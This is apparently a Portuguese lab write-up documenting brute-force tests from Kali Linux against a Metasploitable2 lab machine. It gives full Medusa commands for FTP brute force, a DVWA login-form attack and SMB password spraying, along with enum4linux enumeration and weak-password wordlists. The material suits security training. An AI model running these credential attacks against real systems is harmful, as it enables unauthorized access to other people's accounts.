# Ataque de Força Bruta para Testes de Penetração, Utilizando Ferramentas do Kali Linux em Servidor Alvo Metasploitable 2.
Documentação de testes de força bruta utilizando Medusa em um ambiente controlado Metasploitable2.

## Objetivo
Através da técnica, obter acesso não autorizado a um serviço (como FTP, SSH ou um login web)

## Força Bruta em FTP
### Metasploitable2/ Kali Linux


- A primeira etapa é identificar  a rede do alvo, obtendo seu endereço de IP. 
- O comando Nmap e ip tem como objetivo de escanear as portas abertas.
- Em Kali linux é criado uma lista de possíveis usuários (users.txt) e senhas (pass.txt).
- O comando abaixo foi realizado o teste de força bruta no protocolo FTP usando a ferramenta Medusa.
```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp
```
- -h 192.168.56.102 - ENDEREÇO DO IP ALVO
- -U users.txt - ARQUIVO COM NOME DOS USUARIOS
- -P pass.txt - ARQUIVO COM AS SENHAS
- -M ftp - MODULO DE ATAQUE FTP

✅Ataque identificado, teste bem-sucedido, o Medusa retornou a credencial válida para login: 
|Usuário: *******|
|----------------|

|Senha: ********|
|--------------|

### Formulário web DVWA

- A simulação do ataque de automação de formulário (realizando login). A primeira etapa é no navegador digitar o comando: http://ip da maquina/dvwa/login.php
- Tecla F12, chamada de Ferramentas do Desenvolvedor (Developer Tools) usada para abrir a ferramenta Network (ou Rede) permite monitorar e analisar as requisições de rede de um site, Post seguindo por ReQuest onde é possível visualizar usuário e senha.
-  Em Kali linux é criado uma lista de possiveis usuarios (users.txt) e senhas (pass.txt).

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m "PAGE:/dvwa/login.php;FORM:username=^USER^&password=^PASS^&Login=Login;FAIL-LOGIN:Login failed" -t 6
```
- -h 192.168.56.102 - ENDEREÇO DO IP ALVO
- -u users.txt - ARQUIVO COM NOME DOS USUARIOS
- -p pass.txt - ARQUIVO COM AS SENHAS
- -M http - MODO INTERAÇÃO DE APLICAÇÕES WEB
- -m PAGE - O CAMINHO DO FORMULARIO DE LOGIN DO SERVIDOR
- -m FORM - CORPO DA REQUISIÇÃO
- -m FAIL-LOGIN - RESPOSTA ESPERADA POR TENTATIVAS DE FALHA
- -t 6 - USA 06 CONECÇÕES SIMULTANEAS. 

Imagem do Teste.


✅Teste bem-sucedido: Login realizado com sucesso, redirecionamento para o painel administrativo do DVWA.


### Password Spraying em SMB

- Ataques de SMB geralmente visam roubar credenciais, compartilhar arquivos instalar malwares (como ransomwares) ou roubar dados, comunicação entre maquinas a simulação inicia em servidores com SMB expostos e com contas com senhas fracas.
- O comando enum4linux 
```
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```
- -a - ATIVA TODAS AS TECNICAS DE ENUMERAÇÃO.
- 192.168.56.102  - ENDEREÇO DO IP ALVO
- tee enum4_output - GRAVA A SAIDA DO COMANDO EM UM ARQUIVO

```
less enum4_output.txt
```

- Criando wordlist de usuários
```
echo -e "user\nmsfadmin\nservice" >smb_users.txt
```
- Criando wordlist de senhas de usuários
```
echo -e "password\n123456\nwelcome123\nmsfadmin" >senhas_spray.txt
```
-  Simulando o ataque
```
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
- -h 192.168.56.102  - ENDEREÇO DO IP ALVO
- -U smb_users.txt- LISTA DE ARQUIVO COM NOME DOS USUARIOS
- -P senhas_spray.txt- LISTA DE SENHAS FRACAS
- -M smbnt  - MODO ESPECIFICO PARA ATAQUES SMB
- -t 2   - SIMULA 02 ATAQUES SIMULTANEOSS. 
- -T 50 - ATE 50 ROUTS EM PARALELO

```
smbclient -L //192.168.56.102 -U msfadmin
```
✅Teste bem-sucedido: Login realizado com sucesso, redirecionamento para o painel administrativo SMB